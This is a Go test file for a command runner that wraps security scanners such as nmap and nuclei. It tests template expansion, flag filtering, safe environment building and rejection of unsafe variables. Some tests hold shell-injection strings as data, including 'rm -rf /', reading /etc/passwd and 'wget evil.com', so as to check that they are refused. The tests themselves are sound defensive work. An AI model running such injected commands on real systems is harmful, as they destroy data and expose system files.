package tools

import (
	"bytes"
	"compress/gzip"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// ── expandTemplate ─────────────────────────────────────────────────────────

func TestExpandTemplate_Simple(t *testing.T) {
	got := expandTemplate("nmap -sV {target}", map[string]string{"target": "10.0.0.1"})
	if got != "nmap -sV 10.0.0.1" {
		t.Fatalf("got %q", got)
	}
}

func TestExpandTemplate_DefaultValue(t *testing.T) {
	// When var is not provided, use the default after the colon.
	got := expandTemplate("nmap {flags:-sV --top-ports 1000} {target}", map[string]string{"target": "10.0.0.1"})
	if got != "nmap -sV --top-ports 1000 10.0.0.1" {
		t.Fatalf("got %q", got)
	}
}

func TestExpandTemplate_OverrideDefault(t *testing.T) {
	got := expandTemplate("nmap {flags:-sV} {target}", map[string]string{
		"target": "10.0.0.1",
		"flags":  "-Pn -p 80",
	})
	if got != "nmap -Pn -p 80 10.0.0.1" {
		t.Fatalf("got %q", got)
	}
}

func TestExpandTemplate_MissingVarNoDefault(t *testing.T) {
	// Missing var with no default → empty string.
	got := expandTemplate("tool {target} {flags}", map[string]string{"target": "x.com"})
	if got != "tool x.com " {
		t.Fatalf("got %q", got)
	}
}

func TestExpandTemplate_NilVars(t *testing.T) {
	got := expandTemplate("echo {target:localhost}", nil)
	if got != "echo localhost" {
		t.Fatalf("got %q", got)
	}
}

func TestExpandTemplate_UnsafeVarDropped(t *testing.T) {
	// Variable value with shell metacharacters should be dropped.
	got := expandTemplate("tool {target}", map[string]string{"target": "x.com; rm -rf /"})
	if strings.Contains(got, "rm") {
		t.Fatalf("unsafe value not dropped: %q", got)
	}
	if got != "tool " {
		t.Fatalf("expected empty substitution, got %q", got)
	}
}

func TestExpandTemplate_MultipleVars(t *testing.T) {
	tmpl := "{binary} -t {target} -p {port} {flags}"
	vars := map[string]string{"binary": "nmap", "target": "10.0.0.1", "port": "80,443", "flags": "-sV"}
	got := expandTemplate(tmpl, vars)
	if got != "nmap -t 10.0.0.1 -p 80,443 -sV" {
		t.Fatalf("got %q", got)
	}
}

// ── sanitizeVarValue ───────────────────────────────────────────────────────

func TestSanitizeVarValue_Clean(t *testing.T) {
	cases := []string{
		"example.com",
		"10.0.0.1",
		"https://example.com/path",
		"-sV --top-ports 1000",
		"80,443,8080",
		"/usr/share/wordlists/common.txt",
	}
	for _, c := range cases {
		safe, err := sanitizeVarValue(c)
		if err != nil {
			t.Errorf("rejected clean value %q: %v", c, err)
		}
		if safe != c {
			t.Errorf("mangled value: %q → %q", c, safe)
		}
	}
}

func TestSanitizeVarValue_Unsafe(t *testing.T) {
	cases := []string{
		"x.com; rm -rf /",
		"x.com | cat /etc/passwd",
		"x.com & wget evil.com",
		"$(whoami)",
		"`id`",
		"x.com > /tmp/out",
		"x.com < /etc/passwd",
		"test\\ninjection",
		"x{y}z",
		"echo !bang",
	}
	for _, c := range cases {
		_, err := sanitizeVarValue(c)
		if err == nil {
			t.Errorf("accepted unsafe value %q", c)
		}
	}
}

// ── sanitizeFlags ──────────────────────────────────────────────────────────

func TestSanitizeFlags_NoContamination(t *testing.T) {
	// Flags that belong to the tool should be kept.
	got := sanitizeFlags("nuclei", "-tags cve -severity critical")
	if got != "-tags cve -severity critical" {
		t.Fatalf("got %q", got)
	}
}

func TestSanitizeFlags_CrossToolRemoved(t *testing.T) {
	// Nuclei flags on nmap should be stripped.
	got := sanitizeFlags("nmap", "-sV -tags cve -severity critical")
	if strings.Contains(got, "-tags") || strings.Contains(got, "-severity") {
		t.Fatalf("cross-tool flags not removed: %q", got)
	}
	if !strings.Contains(got, "-sV") {
		t.Fatalf("-sV should be kept for nmap: %q", got)
	}
}

func TestSanitizeFlags_TargetDuplicatesStripped(t *testing.T) {
	// -u and -d flags always stripped (duplicate the command template).
	got := sanitizeFlags("httpx", "-u example.com -title")
	if strings.Contains(got, "-u ") {
		t.Fatalf("-u not stripped: %q", got)
	}
}

func TestSanitizeFlags_Empty(t *testing.T) {
	got := sanitizeFlags("nmap", "")
	if got != "" {
		t.Fatalf("got %q", got)
	}
}

func TestSanitizeFlags_NmapFlagsOnNmap(t *testing.T) {
	// Nmap-specific flags should NOT be stripped from nmap itself.
	got := sanitizeFlags("nmap", "-oX - -sV --top-ports 100 -sC -Pn")
	if got != "-oX - -sV --top-ports 100 -sC -Pn" {
		t.Fatalf("nmap flags incorrectly stripped from nmap: %q", got)
	}
}

// ── shellSplit ─────────────────────────────────────────────────────────────

func TestShellSplit_Simple(t *testing.T) {
	got := shellSplit("nmap -sV 10.0.0.1")
	want := []string{"nmap", "-sV", "10.0.0.1"}
	assertStringSlice(t, got, want)
}

func TestShellSplit_SingleQuotes(t *testing.T) {
	got := shellSplit("grep -r 'hello world' /tmp")
	want := []string{"grep", "-r", "hello world", "/tmp"}
	assertStringSlice(t, got, want)
}

func TestShellSplit_DoubleQuotes(t *testing.T) {
	got := shellSplit(`echo "hello world" foo`)
	want := []string{"echo", "hello world", "foo"}
	assertStringSlice(t, got, want)
}

func TestShellSplit_MixedQuotes(t *testing.T) {
	got := shellSplit(`cmd "arg one" 'arg two' plain`)
	want := []string{"cmd", "arg one", "arg two", "plain"}
	assertStringSlice(t, got, want)
}

func TestShellSplit_ExtraSpaces(t *testing.T) {
	got := shellSplit("  cmd   arg1   arg2  ")
	want := []string{"cmd", "arg1", "arg2"}
	assertStringSlice(t, got, want)
}

func TestShellSplit_Empty(t *testing.T) {
	got := shellSplit("")
	if len(got) != 1 || got[0] != "" {
		t.Fatalf("expected [\"\"], got %v", got)
	}
}

func TestShellSplit_QuotedSpaceInMiddle(t *testing.T) {
	got := shellSplit(`nmap -oG "output file.txt" 10.0.0.1`)
	want := []string{"nmap", "-oG", "output file.txt", "10.0.0.1"}
	assertStringSlice(t, got, want)
}

// ── extractBinary ──────────────────────────────────────────────────────────

func TestExtractBinary_Simple(t *testing.T) {
	cases := map[string]string{
		"nmap -sV 10.0.0.1": "nmap",
		"/usr/bin/nmap -sV": "/usr/bin/nmap",
		"nuclei -t cves/":   "nuclei",
		"":                  "",
		"single":            "single",
		"  padded  ":        "padded",
	}
	for input, want := range cases {
		got := extractBinary(input)
		if got != want {
			t.Errorf("extractBinary(%q) = %q, want %q", input, got, want)
		}
	}
}

// ── resolvePreset ──────────────────────────────────────────────────────────

func TestResolvePreset_DirectMatch(t *testing.T) {
	m := &ToolManifest{
		Name: "testtool",
		Presets: map[string]Preset{
			"quick": {Flags: "--fast", Params: map[string]string{"threads": "10"}},
		},
	}
	args := map[string]string{"preset": "quick", "target": "x.com"}
	resolvePreset(m, args)

	if args["flags"] != "--fast" {
		t.Fatalf("flags not set: %v", args)
	}
	if args["threads"] != "10" {
		t.Fatalf("params not applied: %v", args)
	}
	if _, ok := args["preset"]; ok {
		t.Fatal("preset key not deleted")
	}
}

func TestResolvePreset_CaseInsensitive(t *testing.T) {
	m := &ToolManifest{
		Name: "testtool",
		Presets: map[string]Preset{
			"Quick": {Flags: "--fast"},
		},
	}
	args := map[string]string{"preset": "quick"} // lowercase
	resolvePreset(m, args)

	if args["flags"] != "--fast" {
		t.Fatalf("case-insensitive match failed: %v", args)
	}
}

func TestResolvePreset_SynonymMatch(t *testing.T) {
	m := &ToolManifest{
		Name: "testtool",
		Presets: map[string]Preset{
			"quick": {Flags: "--quick"},
		},
	}
	args := map[string]string{"preset": "default"} // synonym for quick
	resolvePreset(m, args)

	if args["flags"] != "--quick" {
		t.Fatalf("synonym match failed: %v", args)
	}
}

func TestResolvePreset_NoPreset(t *testing.T) {
	m := &ToolManifest{Name: "testtool"}
	args := map[string]string{"target": "x.com"}
	resolvePreset(m, args)

	// Should not modify args at all.
	if _, ok := args["flags"]; ok {
		t.Fatal("flags unexpectedly set")
	}
}

func TestResolvePreset_ExplicitFlagsNotOverridden(t *testing.T) {
	m := &ToolManifest{
		Name: "testtool",
		Presets: map[string]Preset{
			"quick": {Flags: "--preset-flags"},
		},
	}
	args := map[string]string{"preset": "quick", "flags": "--my-flags"}
	resolvePreset(m, args)

	// Explicit flags should take priority.
	if args["flags"] != "--my-flags" {
		t.Fatalf("explicit flags overridden: %v", args)
	}
}

func TestResolvePreset_ParamsAsFallbacks(t *testing.T) {
	m := &ToolManifest{
		Name: "testtool",
		Presets: map[string]Preset{
			"quick": {Params: map[string]string{"threads": "10", "depth": "2"}},
		},
	}
	args := map[string]string{"preset": "quick", "threads": "50"}
	resolvePreset(m, args)

	// threads already set → should not be overridden. depth should be added.
	if args["threads"] != "50" {
		t.Fatalf("existing param overridden: %v", args)
	}
	if args["depth"] != "2" {
		t.Fatalf("param not applied as fallback: %v", args)
	}
}

func TestResolvePreset_UnknownPreset(t *testing.T) {
	m := &ToolManifest{
		Name: "testtool",
		Presets: map[string]Preset{
			"quick": {Flags: "--fast"},
		},
	}
	args := map[string]string{"preset": "nonexistent"}
	resolvePreset(m, args)

	// Should remove the preset key but not set flags.
	if _, ok := args["preset"]; ok {
		t.Fatal("preset key not deleted on unknown")
	}
	if _, ok := args["flags"]; ok {
		t.Fatal("flags set for unknown preset")
	}
}

// ── buildSafeEnv ───────────────────────────────────────────────────────────

func TestBuildSafeEnv_FiltersUnsafe(t *testing.T) {
	// Set a safe and unsafe env var.
	t.Setenv("HOME", "/home/test")
	t.Setenv("ZOIDBERG_SECRET", "hunter2")

	r := NewRunner(false)
	env := r.buildSafeEnv()

	found := make(map[string]bool)
	for _, kv := range env {
		key := kv[:strings.IndexByte(kv, '=')]
		found[key] = true
	}

	if !found["HOME"] {
		t.Error("HOME should be in safe env")
	}
	if found["ZOIDBERG_SECRET"] {
		t.Error("ZOIDBERG_SECRET should be filtered out")
	}
}

func TestBuildSafeEnv_PassthroughKeys(t *testing.T) {
	t.Setenv("MY_CUSTOM_VAR", "hello")

	r := NewRunner(false, "MY_CUSTOM_VAR")
	env := r.buildSafeEnv()

	found := false
	for _, kv := range env {
		if strings.HasPrefix(kv, "MY_CUSTOM_VAR=") {
			found = true
			break
		}
	}
	if !found {
		t.Error("passthrough key MY_CUSTOM_VAR should be in env")
	}
}

func TestBuildSafeEnv_PrefixMatch(t *testing.T) {
	// LC_ is a prefix in safeEnvKeys.
	t.Setenv("LC_ALL", "en_US.UTF-8")

	r := NewRunner(false)
	env := r.buildSafeEnv()

	found := false
	for _, kv := range env {
		if strings.HasPrefix(kv, "LC_ALL=") {
			found = true
			break
		}
	}
	if !found {
		t.Error("LC_ALL should match LC_ prefix")
	}
}

func TestBuildSafeEnv_GOPATHPrepended(t *testing.T) {
	t.Setenv("GOPATH", "/custom/go")
	t.Setenv("PATH", "/usr/bin")

	r := NewRunner(false)
	env := r.buildSafeEnv()

	for _, kv := range env {
		if strings.HasPrefix(kv, "PATH=") {
			if !strings.HasPrefix(kv, "PATH=/custom/go/bin:") && !strings.HasPrefix(kv, "PATH=/custom/go/bin;") {
				t.Fatalf("GOPATH/bin not prepended to PATH: %s", kv)
			}
			return
		}
	}
	t.Fatal("PATH not found in env")
}

// ── resolveBinary ──────────────────────────────────────────────────────────

func TestResolveBinary_FoundInPath(t *testing.T) {
	// Create a temp dir with a fake binary.
	tmpDir := t.TempDir()
	fakeBin := filepath.Join(tmpDir, "faketool")
	if err := os.WriteFile(fakeBin, []byte("#!/bin/sh"), 0o755); err != nil {
		t.Fatal(err)
	}

	t.Setenv("GOPATH", tmpDir) // so GOPATH/bin doesn't interfere
	t.Setenv("PATH", tmpDir)

	r := NewRunner(false)
	got := r.resolveBinary("faketool")
	if got == "" {
		t.Fatal("expected to resolve faketool")
	}
	if !strings.HasSuffix(got, "faketool") {
		t.Fatalf("unexpected path: %s", got)
	}
}

func TestResolveBinary_NotFound(t *testing.T) {
	t.Setenv("GOPATH", t.TempDir())
	t.Setenv("PATH", t.TempDir())

	r := NewRunner(false)
	got := r.resolveBinary("nonexistent-tool-xyz")
	if got != "" {
		t.Fatalf("expected empty, got %q", got)
	}
}

// ── maybeDecompress ────────────────────────────────────────────────────────

func TestMaybeDecompress_PlainText(t *testing.T) {
	data := []byte("hello world")
	got := maybeDecompress(data)
	if !bytes.Equal(got, data) {
		t.Fatalf("plain text should pass through unchanged")
	}
}

func TestMaybeDecompress_Gzip(t *testing.T) {
	// Compress with gzip.
	var buf bytes.Buffer
	w := gzip.NewWriter(&buf)
	w.Write([]byte("compressed payload"))
	w.Close()

	got := maybeDecompress(buf.Bytes())
	if string(got) != "compressed payload" {
		t.Fatalf("gzip decompression failed: %q", got)
	}
}

func TestMaybeDecompress_TooShort(t *testing.T) {
	got := maybeDecompress([]byte{0x78})
	if len(got) != 1 {
		t.Fatalf("single byte should pass through")
	}
}

func TestMaybeDecompress_Empty(t *testing.T) {
	got := maybeDecompress(nil)
	if got != nil {
		t.Fatalf("nil should return nil")
	}
}

// ── stripFlagAndValue ──────────────────────────────────────────────────────

func TestStripFlagAndValue(t *testing.T) {
	cases := []struct {
		input string
		flag  string
		want  string
	}{
		{"-sV -tags cve -Pn", "-tags", "-sV -Pn"},
		{"-tags cve", "-tags", ""},
		{"-sV", "-tags", "-sV"},
		{"", "-tags", ""},
		{"-severity critical -sV", "-severity", "-sV"},
		{"-t cves/ -sV", "-t ", "-sV"},
	}
	for _, tc := range cases {
		got := strings.TrimSpace(stripFlagAndValue(tc.input, tc.flag))
		want := strings.TrimSpace(tc.want)
		if got != want {
			t.Errorf("stripFlagAndValue(%q, %q) = %q, want %q", tc.input, tc.flag, got, want)
		}
	}
}

// ── NewRunner ──────────────────────────────────────────────────────────────

func TestNewRunner(t *testing.T) {
	r := NewRunner(true, "CUSTOM_KEY", "ANOTHER_KEY")
	if !r.autoInstall {
		t.Error("autoInstall not set")
	}
	if len(r.envPassthrough) != 2 {
		t.Fatalf("envPassthrough len: %d", len(r.envPassthrough))
	}
	if r.envPassthrough[0] != "CUSTOM_KEY" || r.envPassthrough[1] != "ANOTHER_KEY" {
		t.Fatalf("envPassthrough: %v", r.envPassthrough)
	}
}

func TestNewRunner_Defaults(t *testing.T) {
	r := NewRunner(false)
	if r.autoInstall {
		t.Error("autoInstall should be false")
	}
	if len(r.envPassthrough) != 0 {
		t.Fatalf("envPassthrough should be empty: %v", r.envPassthrough)
	}
	if r.limiter != nil {
		t.Error("limiter should be nil")
	}
}

// ── Integration: Run() with a real command ─────────────────────────────────

func TestRun_Echo(t *testing.T) {
	r := NewRunner(false)
	manifest := &ToolManifest{
		Name:    "echo",
		Command: "echo {target}",
	}
	result := r.Run(t.Context(), manifest, map[string]string{"target": "hello"})

	if result.Error != nil {
		t.Fatalf("unexpected error: %v", result.Error)
	}
	if result.ExitCode != 0 {
		t.Fatalf("exit code: %d", result.ExitCode)
	}
	if !strings.Contains(string(result.Stdout), "hello") {
		t.Fatalf("stdout: %q", result.Stdout)
	}
	if result.Command != "echo hello" {
		t.Fatalf("command: %q", result.Command)
	}
	if result.Duration == 0 {
		t.Fatal("duration should be > 0")
	}
}

func TestRun_UnsafeVarRejected(t *testing.T) {
	r := NewRunner(false)
	manifest := &ToolManifest{
		Name:    "echo",
		Command: "echo {target}",
	}
	result := r.Run(t.Context(), manifest, map[string]string{"target": "x; rm -rf /"})

	if result.Error == nil {
		t.Fatal("expected error for unsafe variable")
	}
	if !strings.Contains(result.Error.Error(), "unsafe variable") {
		t.Fatalf("unexpected error: %v", result.Error)
	}
}

func TestRun_MissingBinary(t *testing.T) {
	r := NewRunner(false) // autoInstall = false
	manifest := &ToolManifest{
		Name:    "nonexistent",
		Command: "nonexistent-binary-xyz-123 -t {target}",
	}
	result := r.Run(t.Context(), manifest, map[string]string{"target": "x.com"})

	if result.Error == nil {
		t.Fatal("expected error for missing binary")
	}
	if !strings.Contains(result.Error.Error(), "not found") {
		t.Fatalf("unexpected error: %v", result.Error)
	}
}

func TestRunWithStdin_Echo(t *testing.T) {
	r := NewRunner(false)
	manifest := &ToolManifest{
		Name:    "cat",
		Command: "cat",
	}
	stdin := []byte("piped input\n")
	result := r.RunWithStdin(t.Context(), manifest, map[string]string{}, stdin)

	if result.Error != nil {
		t.Fatalf("unexpected error: %v", result.Error)
	}
	if !strings.Contains(string(result.Stdout), "piped input") {
		t.Fatalf("stdin not piped: %q", result.Stdout)
	}
}

func TestRun_QuickPresetApplied(t *testing.T) {
	r := NewRunner(false)
	manifest := &ToolManifest{
		Name:    "echo",
		Command: "echo {flags}",
		Presets: map[string]Preset{
			"quick": {Flags: "--quick-mode"},
		},
	}
	// No flags in vars → quick preset should be applied.
	result := r.Run(t.Context(), manifest, map[string]string{})

	if result.Error != nil {
		t.Fatalf("unexpected error: %v", result.Error)
	}
	if !strings.Contains(string(result.Stdout), "--quick-mode") {
		t.Fatalf("quick preset not applied: stdout=%q, cmd=%q", result.Stdout, result.Command)
	}
}

func TestRun_ExplicitFlagsOverrideQuick(t *testing.T) {
	r := NewRunner(false)
	manifest := &ToolManifest{
		Name:    "echo",
		Command: "echo {flags}",
		Presets: map[string]Preset{
			"quick": {Flags: "--quick-mode"},
		},
	}
	result := r.Run(t.Context(), manifest, map[string]string{"flags": "--my-flags"})

	if result.Error != nil {
		t.Fatalf("unexpected error: %v", result.Error)
	}
	if strings.Contains(string(result.Stdout), "quick-mode") {
		t.Fatalf("quick preset should not override explicit flags: %q", result.Stdout)
	}
}

// ── helpers ────────────────────────────────────────────────────────────────

func assertStringSlice(t *testing.T, got, want []string) {
	t.Helper()
	if len(got) != len(want) {
		t.Fatalf("len: got %d (%v), want %d (%v)", len(got), got, len(want), want)
	}
	for i := range got {
		if got[i] != want[i] {
			t.Fatalf("index %d: got %q, want %q (full: %v)", i, got[i], want[i], got)
		}
	}
}
